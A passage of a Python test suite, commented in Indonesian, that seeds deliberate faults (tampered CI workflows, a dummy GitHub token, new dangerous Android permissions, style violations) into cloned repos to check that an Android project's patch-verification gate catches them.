    shutil.rmtree(kurungkts, ignore_errors=True)


    acu = klon(tmp, "acuhantu")
    berkas_agen = os.path.join(acu, "AGENTS.md")
    with open(berkas_agen, encoding="utf-8") as f:
        isi_agen = f.read()
    with open(berkas_agen, "w", encoding="utf-8") as f:
        f.write(isi_agen + "\nAcuan hantu: `KelasHantu.metodeHantu` dan "
                "metodeHantuPolos() polos.\n")
    rc, out = jalan(acu, [sys.executable, GERBANG])
    periksa("acuan AGENTS tanpa () / tanpa backtick tertangkap (Audit 2929)",
            rc != 0 and rc != 124 and "metodeHantu" in out)
    shutil.rmtree(acu, ignore_errors=True)

    bekasuji = klon(tmp, "bekasuji")
    berkas_uji_baru = os.path.join(
        bekasuji, "app", "src", "test", "java", "com", "tasirin",
        "vaultwardenhost", "BekasNamaTest.java")
    os.makedirs(os.path.dirname(berkas_uji_baru), exist_ok=True)
    with open(berkas_uji_baru, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\n"
                "public class BekasNamaTest {\n"
                "    static boolean batalTunda() { return true; }\n"
                "    @org.junit.Test public void pakai() {\n"
                "        org.junit.Assert.assertTrue(batalTunda());\n"
                "    }\n}\n")
    rc, out = jalan(bekasuji, [sys.executable, GERBANG, "--semua"])
    periksa("helper uji bernama bekas-hapusan tak lagi GAGAL palsu "
            "(Audit 2930)", rc == 0 and "bekas-hapusan" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(bekasuji, ignore_errors=True)

    selaras1 = klon(tmp, "selaras1")
    berkas_am1 = os.path.join(
        selaras1, ".github", "workflows", "auto-merge.yml")
    with open(berkas_am1, encoding="utf-8") as f:
        isi_am1 = f.read()
    isi_am1b = isi_am1.replace("tools/uji-cek-cepat-1\\.py$|", "", 1)
    assert isi_am1b != isi_am1, "racun selaras1 tidak menembak"
    with open(berkas_am1, "w", encoding="utf-8") as f:
        f.write(isi_am1b)
    rc, out = jalan(selaras1,
                    [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("pola HARUS_BUILD kurang satu path: gerbang gagal "
            "(Audit 3029)",
            rc != 0 and rc != 124 and "HARUS_BUILD" in out)
    shutil.rmtree(selaras1, ignore_errors=True)

    selaras0 = klon(tmp, "selaras0")
    rc, out = jalan(selaras0,
                    [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("workflow bersih: cek selarasan lolos (Audit 3029)",
            rc == 0, "" if rc == 0 else out[-400:])
    shutil.rmtree(selaras0, ignore_errors=True)

    def _rentang2893_racun(klon_r):
        p = os.path.join(
            klon_r, "app", "src", "main", "java", "com",
            "tasirin", "vaultwardenhost", "Util.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static String ujiRentang2893(String s) "
                "{ return s.toLowerCase(); }", 1))
        p2 = os.path.join(klon_r, "CHANGELOG.md")
        with open(p2, "a", encoding="utf-8") as f:
            f.write("\n")

    rentang2893a = klon(tmp, "rentang2893a")
    _rentang2893_racun(rentang2893a)
    git(rentang2893a, "add", "-A")
    git(rentang2893a, "commit", "-qm", "test: racun rentang uji")
    rc, out = jalan(rentang2893a,
                    [sys.executable, GERBANG,
                     "--rentang", "ngawur..banget"])
    periksa("rentang tak valid: GAGAL terang + cadangan "
            "tetap menangkap racun (Audit 3581)",
            rc != 0 and rc != 124 and "rentang tak valid"
            in out and "Audit 3581" in out
            and "tanpa Locale.US/" in out)
    shutil.rmtree(rentang2893a, ignore_errors=True)

    rentang3581 = klon(tmp, "rentang3581")
    rc, out = jalan(rentang3581,
                    [sys.executable, GERBANG, "--rentang",
                     "1234567890abcdef1234567890abcdef12345678"
                     "...HEAD"])
    periksa("rentang sha tak dikenal di pohon bersih: "
            "gerbang gagal tertutup (Audit 3581)",
            rc != 0 and rc != 124 and "Audit 3581" in out)
    shutil.rmtree(rentang3581, ignore_errors=True)

    # Audit 3639: ujung kiri nol diikat titik temu
    # origin/main - secret perantara sesudah titik temu
    # tertangkap; tanpa ikatan gagal terang.
    rentang3639 = klon(tmp, "rentang3639")
    git(rentang3639, "update-ref",
        "refs/remotes/origin/main", "HEAD")
    with open(os.path.join(rentang3639, "catatan3639.txt"),
              "w", encoding="utf-8") as f:
        f.write("token " + "ghp_" + "A" * 36 + "\n")
    git(rentang3639, "add", "-A")
    git(rentang3639, "commit", "-qm", "test: secret 3639")
    for i3639 in range(5):
        with open(os.path.join(rentang3639, "catatan3639.txt"),
                  "a", encoding="utf-8") as f:
            f.write("bersih %d\n" % i3639)
        git(rentang3639, "add", "-A")
        git(rentang3639, "commit", "-qm",
            "test: bersih 3639 %d" % i3639)
    rc, out = jalan(rentang3639,
                    [sys.executable, GERBANG, "--rentang",
                     "0" * 40 + "...HEAD"])
    periksa("rentang ujung nol secret perantara: gerbang "
            "gagal (Audit 3639)",
            rc != 0 and rc != 124
            and "Secret pada commit perantara" in out)
    shutil.rmtree(rentang3639, ignore_errors=True)

    rentang3639b = klon(tmp, "rentang3639b")
    git(rentang3639b, "update-ref",
        "refs/remotes/origin/main", "HEAD")
    for i3639 in range(2):
        with open(os.path.join(rentang3639b, "CHANGELOG.md"),
                  "a", encoding="utf-8") as f:
            f.write("\n<!-- bersih 3639 %d -->\n" % i3639)
        git(rentang3639b, "add", "-A")
        git(rentang3639b, "commit", "-qm",
            "test: bersih saja 3639 %d" % i3639)
    rc, out = jalan(rentang3639b,
                    [sys.executable, GERBANG, "--rentang",
                     "0" * 40 + "...HEAD"])
    periksa("rentang ujung nol bersih sesudah titik temu: "
            "gerbang lolos (Audit 3639)", rc == 0,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(rentang3639b, ignore_errors=True)

    rentang3639c = klon(tmp, "rentang3639c")
    rc, out = jalan(rentang3639c,
                    [sys.executable, GERBANG, "--rentang",
                     "...HEAD"])
    periksa("rentang ujung kosong tanpa origin/main: "
            "gagal terang (Audit 3639)",
            rc != 0 and rc != 124 and "Audit 3639" in out)
    git(rentang3639c, "update-ref",
        "refs/remotes/origin/main", "HEAD")
    rc, out = jalan(rentang3639c,
                    [sys.executable, GERBANG, "--rentang",
                     "0" * 40 + "...HEAD"])
    periksa("rentang ujung nol tanpa commit baru: gagal "
            "terang (Audit 3639)",
            rc != 0 and rc != 124 and "Audit 3639" in out)
    shutil.rmtree(rentang3639c, ignore_errors=True)

    rentang2893b = klon(tmp, "rentang2893b")
    rc, out = jalan(rentang2893b,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("rentang sah di pohon bersih: gerbang lolos "
            "(Audit 2893)", rc == 0,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(rentang2893b, ignore_errors=True)

    rentang2893c = klon(tmp, "rentang2893c")
    git(rentang2893c, "checkout", "-q", "--orphan",
        "satu2893")
    git(rentang2893c, "add", "-A")
    git(rentang2893c, "commit", "-qm", "satu-satunya")
    rc, out = jalan(rentang2893c,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("repo satu commit: gerbang gagal terang "
            "bukan lolos diam-diam (Audit 2893)",
            rc != 0 and rc != 124 and "tak terbaca" in out)
    shutil.rmtree(rentang2893c, ignore_errors=True)

    mode2894 = klon(tmp, "mode2894")
    _rentang2893_racun(mode2894)
    git(mode2894, "add", "-A")
    git(mode2894, "commit", "-qm", "racun mode uji")
    rc, out = jalan(mode2894,
                    [sys.executable, GERBANG,
                     "--hanya-workflow"])
    periksa("kontrak mode: --hanya-workflow buta racun "
            "diff Java (Audit 2894)", rc == 0,
            "" if rc == 0 else out[-400:])
    rc, out = jalan(mode2894,
                    [sys.executable, GERBANG, "--semua"])
    periksa("klon sama di --semua: racun diff tertangkap "
            "(Audit 2894)",
            rc != 0 and rc != 124 and "tanpa Locale.US/"
            in out)
    shutil.rmtree(mode2894, ignore_errors=True)

    def racun_workflow(nama, ubah, label, frag):
        klon_w = klon(tmp, nama)
        ubah(klon_w)
        git(klon_w, "add", "-A")
        git(klon_w, "commit", "-qm", "racun workflow uji")
        rc, out = jalan(klon_w,
                        [sys.executable, GERBANG,
                         "--hanya-workflow"])
        periksa(label, rc != 0 and rc != 124 and frag in out)
        shutil.rmtree(klon_w, ignore_errors=True)

    def _wf2908_labeler(klon_w):
        p = os.path.join(klon_w, ".github", "labeler.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace("app/src/main/**",
                                "app/src/ngawur2896/**", 1))
    def _wf2917_kuras(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "label-audit.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "dipercaya=0",
                "dipercaya=0\n          "
                "x=$(cat <(echo uji))", 1))
    racun_workflow("wf2917kuras", _wf2917_kuras,
                   "substitusi proses di run: workflow: "
                   "gerbang gagal (Audit 2917)",
                   "substitusi proses")
    def _wf2889_komentar(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "python3 tools/verifikasi-patch.py --rentang",
                "# python3 tools/verifikasi-patch.py --rentang"))
    racun_workflow("wf2889komentar", _wf2889_komentar,
                   "langkah wajib dikomentari utuh: gerbang "
                   "gagal (Audit 2889)",
                   "kehilangan langkah wajib")

    def _wf3049_binary(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-binary.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "python3 tools/verifikasi-patch.py --rentang",
                "# python3 tools/verifikasi-patch.py --rentang"))
    racun_workflow("wf3049binary", _wf3049_binary,
                   "langkah wajib build-binary dikomentari: "
                   "gerbang gagal (Audit 3049)",
                   "kehilangan langkah wajib")

    def _wf3081_komentar(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "python3 tools/verifikasi-patch.py --rentang",
                "echo ok # python3 tools/verifikasi-patch.py "
                "--rentang"))
    racun_workflow("wf3081komentar", _wf3081_komentar,
                   "penanda wajib hanya di komentar sebaris: "
                   "gerbang gagal (Audit 3081)",
                   "kehilangan langkah wajib")

    def _wf3088_pemisah(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "python3 tools/verifikasi-patch.py --rentang",
                "echo ok;# python3 tools/verifikasi-patch.py "
                "--rentang"))
    racun_workflow("wf3088pemisah", _wf3088_pemisah,
                   "penanda wajib sesudah pemisah ;: "
                   "gerbang gagal (Audit 3088)",
                   "kehilangan langkah wajib")

    def _wf3089_echo(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "python3 tools/verifikasi-patch.py --rentang",
                "echo tools/verifikasi-patch.py --rentang"))
    racun_workflow("wf3089echo", _wf3089_echo,
                   "penanda wajib hanya dicetak echo di "
                   "run:: gerbang gagal (Audit 3089)",
                   "kehilangan langkah wajib")

    def _wf3089_nama(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        isi = isi.replace(
            "python3 tools/verifikasi-patch.py --rentang",
            "true")
        isi = isi.replace(
            "- name: Verifikasi patch (tanpa SDK Android)",
            "- name: Verifikasi patch "
            "tools/verifikasi-patch.py --rentang")
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi)
    racun_workflow("wf3089nama", _wf3089_nama,
                   "penanda wajib hanya di name: langkah: "
                   "gerbang gagal (Audit 3089)",
                   "kehilangan langkah wajib")

    # Audit 3062: qsv telanjang di substitusi proses
    # tak boleh membuat gerbang crash - vonis bersih
    # (LOLOS/GAGAL) tanpa Traceback.
    klon_3062 = klon(tmp, "kuras3062qsv")
    _p3062 = os.path.join(klon_3062, ".github", "actions",
                          "resolve-vw", "action.yml")
    with open(_p3062, encoding="utf-8") as f:
        _isi3062 = f.read()
    with open(_p3062, "w", encoding="utf-8") as f:
        f.write(_isi3062.replace(
            'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
            'echo "tag_mentah=$TAG" > >(qsv)'))
    git(klon_3062, "add", "-A")
    git(klon_3062, "commit", "-qm", "racun qsv telanjang uji")
    rc, out = jalan(klon_3062,
                    [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("qsv telanjang: gerbang memberi vonis, "
            "bukan crash (Audit 3062)",
            rc != 124 and "Traceback" not in out and "Hasil:" in out)
    shutil.rmtree(klon_3062, ignore_errors=True)

    racun_workflow("wf2908labeler", _wf2908_labeler,
                   "glob labeler tak cocok berkas apa pun: "
                   "gerbang gagal (Audit 2908)",
                   "tak mencocokkan satu pun")

    def _wf2908_dependabot(klon_w):
        p = os.path.join(klon_w, ".github", "dependabot.yml")
        with open(p, encoding="utf-8") as f:
            baris_w = f.read().splitlines(keepends=True)
        with open(p, "w", encoding="utf-8") as f:
            f.write("".join(l for l in baris_w
                            if "directory:" not in l))
    racun_workflow("wf2908dependabot", _wf2908_dependabot,
                   "dependabot tanpa directory: gerbang "
                   "gagal (Audit 2908)", "tanpa directory")

    def _wf2908_jobs(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "gitleaks.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace("\njobs:", "\njobx:", 1))
    racun_workflow("wf2908jobs", _wf2908_jobs,
                   "workflow tanpa kunci jobs: gerbang "
                   "gagal (Audit 2908)", "tanpa kunci on/jobs")

    # Audit 3459: APK rilis tanpa berkas .sha256
    # pendamping - daftar kelengkapan dan unggahnya
    # dikunci gerbang supaya penghapusan diam-diam
    # ketahuan sebelum rilis dipromosikan ke latest.
    def _wf3459_daftar(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "\"$APK_NAME\" \"$APK_NAME.sha256\"; do",
                "\"$APK_NAME\"; do", 1))
    racun_workflow("wf3459daftar", _wf3459_daftar,
                   "berkas .sha256 APK hilang dari daftar "
                   "kelengkapan: gerbang gagal (Audit 3459)",
                   "daftar kelengkapan rilis")

    def _wf3459_unggah(klon_w):
        p = os.path.join(klon_w, ".github", "workflows",
                         "build-apk.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "if ! unggah_asset \"$APK_NAME.sha256\"; then",
                "if ! true; then", 1))
    racun_workflow("wf3459unggah", _wf3459_unggah,
                   "unggah berkas .sha256 APK dihapus: "
                   "gerbang gagal (Audit 3459)",
                   "kehilangan unggah")

    def racun_diff(nama, ubah, label, frag, harus_rc=1):
        klon_d = klon(tmp, nama)
        ubah(klon_d)
        git(klon_d, "add", "-A")
        git(klon_d, "commit", "-qm", "test: racun diff uji")
        rc, out = jalan(klon_d,
                        [sys.executable, GERBANG,
                         "--rentang", "HEAD~1..HEAD"])
        if harus_rc:
            ok = rc != 0 and rc != 124 and frag in out
        else:
            ok = rc == 0 and frag in out
        periksa(label, ok)
        shutil.rmtree(klon_d, ignore_errors=True)

    def _sentuh_changelog(klon_d):
        p = os.path.join(klon_d, "CHANGELOG.md")
        with open(p, "a", encoding="utf-8") as f:
            f.write("\n")

    def _jalur_util(klon_d):
        return os.path.join(
            klon_d, "app", "src", "main", "java", "com",
            "tasirin", "vaultwardenhost", "Util.java")

    def _diff2897_locale(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static String ujiLocale2897(String s) "
                "{ return s.toLowerCase(); }", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2897locale", _diff2897_locale,
               "toLowerCase tanpa Locale di diff: gerbang "
               "gagal (Audit 2897)", "tanpa Locale.US/")

    def _diff2897_bekas(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static void ujiBekas2897() "
                "{ batalTunda(); }", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2897bekas", _diff2897_bekas,
               "memanggil metode bekas hapusan di diff: "
               "gerbang gagal (Audit 2897)",
               "yang sudah dihapus")

    def _diff2897_izin(klon_d):
        p = os.path.join(klon_d, "app", "src", "main",
                         "AndroidManifest.xml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "</manifest>",
                "    <uses-permission android:name="
                "\"android.permission.CAMERA\" />\n"
                "</manifest>", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2897izin", _diff2897_izin,
               "izin berbahaya baru di diff: gerbang "
               "gagal (Audit 2897)", "Izin berbahaya baru")

    def _diff2895_print(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static void ujiPrint2895() "
                "{ System.out.println(\"x\"); }", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895print", _diff2895_print,
               "System.out.println di diff: PERINGATAN "
               "terbit, gerbang lolos (Audit 2895)",
               "System.out.println di diff", harus_rc=0)

    def _diff2895_ujibaru(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static int ujiBaru2895(int x) "
                "{ return x + 1; }", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895ujibaru", _diff2895_ujibaru,
               "metode baru tanpa uji: PERINGATAN terbit, "
               "gerbang lolos (Audit 2895)",
               "tanpa jejak di app/src/test", harus_rc=0)

    def _diff2895_ujiubah(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            baris_u = f.read().splitlines(keepends=True)
        awal_u = next(i for i, l in enumerate(baris_u)
                      if "samaHurufAscii(char" in l)
        for i in range(awal_u, len(baris_u)):
            if "a + 32" in baris_u[i]:
                baris_u[i] = baris_u[i].replace(
                    "a + 32", "a + 33", 1)
                break
        with open(p, "w", encoding="utf-8") as f:
            f.write("".join(baris_u))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895ujiubah", _diff2895_ujiubah,
               "metode diubah tanpa uji: PERINGATAN "
               "terbit, gerbang lolos (Audit 2895)",
               "diubah tapi tanpa jejak", harus_rc=0)

    # Audit 3379: kupas_java membuang newline komentar blok,
    # Audit 3379: koordinat _peta_metode geser - hunk atas
    # Audit 3379: cekIntegritasDb (TgBackup :1927-1929, tak
    # Audit 3379: disebut di uji) dulu salah atribut ke
    # Audit 3379: cekIntegritasDbSalinan (disebut di uji) dan
    # Audit 3379: PERINGATAN tak terbit sama sekali.
    def _diff3379_cekIntegritas(klon_d):
        p = os.path.join(klon_d, "app", "src", "main", "java",
                         "com", "tasirin", "vaultwardenhost",
                         "TgBackup.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        assert "SQLiteDatabase.OPEN_READONLY" in isi, \
            "cekIntegritasDb tak ketemu"
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "SQLiteDatabase.OPEN_READONLY",
                "SQLiteDatabase.OPEN_READWRITE", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff3379cekIntegritas", _diff3379_cekIntegritas,
               "hunk cekIntegritasDb sesudah Javadoc: PERINGATAN "
               "metode BENAR terbit, gerbang lolos (Audit 3379)",
               "Metode cekIntegritasDb() diubah", harus_rc=0)

    # Audit 3379: break satu-metode-per-hunk - hunk yang
    # Audit 3379: merentang rahasiaAlarm + rahasiaAlarmTerkunci
    # Audit 3379: (keduanya tak disebut di uji) dulu hanya
    # Audit 3379: memperingatkan yang pertama.
    def _diff3379_rahasiaAlarm(klon_d):
        p = os.path.join(klon_d, "app", "src", "main", "java",
                         "com", "tasirin", "vaultwardenhost",
                         "TgBackup.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        assert "return rahasiaAlarmTerkunci(ctx);" in isi, \
            "rahasiaAlarm tak ketemu"
        assert "private static String rahasiaAlarmTerkunci" in isi, \
            "rahasiaAlarmTerkunci tak ketemu"
        isi = isi.replace(
            "return rahasiaAlarmTerkunci(ctx);",
            'return rahasiaAlarmTerkunci(ctx) + "";', 1)
        isi = isi.replace(
            "private static String rahasiaAlarmTerkunci",
            "static String rahasiaAlarmTerkunci", 1)
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi)
        _sentuh_changelog(klon_d)
    racun_diff("diff3379rahasiaAlarm", _diff3379_rahasiaAlarm,
               "hunk dua metode: PERINGATAN metode KEDUA ikut "
               "terbit, gerbang lolos (Audit 3379)",
               "Metode rahasiaAlarmTerkunci() diubah", harus_rc=0)

    def _diff2895_definisi(klon_d):
        for folder in ("values", "values-in"):
            p = os.path.join(klon_d, "app", "src", "main",
                             "res", folder, "strings.xml")
            with open(p, encoding="utf-8") as f:
                isi = f.read()
            with open(p, "w", encoding="utf-8") as f:
                f.write(isi.replace(
                    "</resources>",
                    "    <string name=\"yatim_2895\">"
                    "x</string>\n</resources>", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895definisi", _diff2895_definisi,
               "definisi string baru tanpa acuan: "
               "PERINGATAN terbit, gerbang lolos "
               "(Audit 2895)", "tanpa acuan", harus_rc=0)

    def _diff2895_boros(klon_d):
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static boolean ujiBoros2895(String s) "
                "{ return s.matches(\"[0-9]+\"); }", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895boros", _diff2895_boros,
               ".matches( di diff: PERINGATAN pola boros "
               "terbit, gerbang lolos (Audit 2895)",
               "Pola boros di baris baru", harus_rc=0)

    def _diff2895_izin(klon_d):
        p = os.path.join(klon_d, "app", "src", "main",
                         "AndroidManifest.xml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "</manifest>",
                "    <uses-permission android:name="
                "\"android.permission.VIBRATE\" />\n"
                "</manifest>", 1))
        _sentuh_changelog(klon_d)
    racun_diff("diff2895izin", _diff2895_izin,
               "izin baru tak berbahaya di diff: "
               "PERINGATAN terbit, gerbang lolos "
               "(Audit 2895)", "Izin baru", harus_rc=0)

    # Audit 3457: 15 izin berbahaya/khusus baru dulu
    # hanya PERINGATAN (gerbang LOLOS) - kini GAGAL.
    # Satu pabrik kecil untuk kelima wakil keluarga
    # (storage, telepon, sensor, media, khusus kuat);
    # kontrol CAMERA (diff2897izin) + VIBRATE
    # (diff2895izin) di atas jangan rusak.
    def _diff3457_izin(nama_izin):
        def _tambah(klon_d):
            p = os.path.join(klon_d, "app", "src", "main",
                             "AndroidManifest.xml")
            with open(p, encoding="utf-8") as f:
                isi = f.read()
            with open(p, "w", encoding="utf-8") as f:
                f.write(isi.replace(
                    "</manifest>",
                    "    <uses-permission android:name="
                    "\"android.permission." + nama_izin
                    + "\" />\n</manifest>", 1))
            _sentuh_changelog(klon_d)
        return _tambah
    racun_diff("diff345701izin", _diff3457_izin(
        "READ_EXTERNAL_STORAGE"),
        "izin berbahaya baru READ_EXTERNAL_STORAGE "
        "di diff: gerbang gagal (Audit 3457)",
        "Izin berbahaya baru")
    racun_diff("diff345702izin", _diff3457_izin(
        "READ_PHONE_STATE"),
        "izin berbahaya baru READ_PHONE_STATE di "
        "diff: gerbang gagal (Audit 3457)",
        "Izin berbahaya baru")
    racun_diff("diff345703izin", _diff3457_izin(
        "BODY_SENSORS"),
        "izin berbahaya baru BODY_SENSORS di diff: "
        "gerbang gagal (Audit 3457)",
        "Izin berbahaya baru")
    racun_diff("diff345704izin", _diff3457_izin(
        "REQUEST_INSTALL_PACKAGES"),
        "izin khusus baru REQUEST_INSTALL_PACKAGES "
        "di diff: gerbang gagal (Audit 3457)",
        "Izin berbahaya baru")
    racun_diff("diff345705izin", _diff3457_izin(
        "READ_MEDIA_IMAGES"),
        "izin berbahaya baru READ_MEDIA_IMAGES di "
        "diff: gerbang gagal (Audit 3457)",
        "Izin berbahaya baru")

    format2922 = klon(tmp, "format2922")
    p_fmt = os.path.join(format2922, "CHANGELOG.md")
    with open(p_fmt, "a", encoding="utf-8") as f:
        f.write("\n")
    git(format2922, "add", "-A")
    git(format2922, "commit", "-qm",
        "ubah sembarang tanpa awalan jenis")
    rc, out = jalan(format2922,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("subjek commit tanpa awalan jenis: gerbang "
            "gagal (Audit 2922)",
            rc != 0 and rc != 124
            and "format aturan repo #3" in out)
    shutil.rmtree(format2922, ignore_errors=True)

    def _diff2922_komentar(klon_d):
        _sentuh_changelog(klon_d)
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    // komentar bebas tanpa nomor audit",
                1))
    racun_diff("diff2922komentar", _diff2922_komentar,
               "komentar Java di luar gaya Audit: gerbang "
               "gagal (Audit 2922)", "di luar gaya")

    def _diff2922_komentar_sah(klon_d):
        _sentuh_changelog(klon_d)
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    // Audit 2922: metode penanda skenario\n"
                "    // lanjutan bloknya ikut sah.\n"
                "    static int ujiKomentar2922() "
                "{ return 29; }", 1))
    racun_diff("diff2922sah", _diff2922_komentar_sah,
               "blok komentar // Audit NNNN: beserta "
               "lanjutannya: gerbang lolos (Audit 2922)",
               "Hasil: LOLOS", harus_rc=0)

    def _diff2922_api(klon_d):
        _sentuh_changelog(klon_d)
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    static java.util.List<String> "
                "ujiApi2922() { return "
                "java.util.List.of(\"a\"); }", 1))
    racun_diff("diff2922api", _diff2922_api,
               "List.of di baris baru main: gerbang gagal "
               "(Audit 2922)", "API di atas 21")

    def _tanam_string2922(klon_d, nama, teks_values,
                          teks_in):
        # Nama wajib ditanam di KEDUA strings.xml - gerbang
        # paritas nama (Audit 765) menggagalkan nama yang
        # cuma ada di satu sisi.
        for folder, teks in (("values", teks_values),
                             ("values-in", teks_in)):
            p = os.path.join(klon_d, "app", "src", "main",
                             "res", folder, "strings.xml")
            with open(p, encoding="utf-8") as f:
                isi = f.read()
            with open(p, "w", encoding="utf-8") as f:
                f.write(isi.replace(
                    "</resources>",
                    '    <string name="' + nama + '">'
                    + teks + "</string>\n</resources>", 1))

    def _diff2922_bahasa(klon_d):
        _sentuh_changelog(klon_d)
        _tanam_string2922(
            klon_d, "uji_bahasa2922",
            "Silakan periksa koneksi anda dan coba lagi",
            "Silakan periksa koneksi anda dan coba lagi")
    racun_diff("diff2922bahasa", _diff2922_bahasa,
               "string UI Indonesia baru di values/: "
               "PERINGATAN bahasa terbit, gerbang lolos "
               "(Audit 2922)", "terindikasi Bahasa Indonesia",
               harus_rc=0)

    bahasa2922ok = klon(tmp, "bahasa2922ok")
    _sentuh_changelog(bahasa2922ok)
    _tanam_string2922(
        bahasa2922ok, "uji_bahasa2922ok",
        "Please check your connection and try again",
        "Silakan periksa koneksi anda dan coba lagi")
    git(bahasa2922ok, "add", "-A")
    git(bahasa2922ok, "commit", "-qm", "test: string Inggris")
    rc, out = jalan(bahasa2922ok,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("string UI Inggris baru di values/: tanpa "
            "PERINGATAN bahasa (Audit 2922)",
            rc == 0 and rc != 124
            and "terindikasi Bahasa" not in out)
    shutil.rmtree(bahasa2922ok, ignore_errors=True)

    def _diff2836_audit_baru(klon_d):
        _sentuh_changelog(klon_d)
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    // Audit " + "99" + "99: penanda skenario "
                "jejak audit", 1))
        # Audit 3321: nomor baru wajib masuk daftar-audit.txt
        # Audit 3321: di commit yang sama (gerbang kesegaran
        # Audit 3321: gagal keras bila tidak) - regenerasi di
        # Audit 3321: sini agar yang diuji tetap hanya
        # Audit 3321: PERINGATAN 2836, bukan kebasian daftar.
        jalan(klon_d, [sys.executable, "tools/daftar-audit.py"])
    racun_diff("diff2836audit", _diff2836_audit_baru,
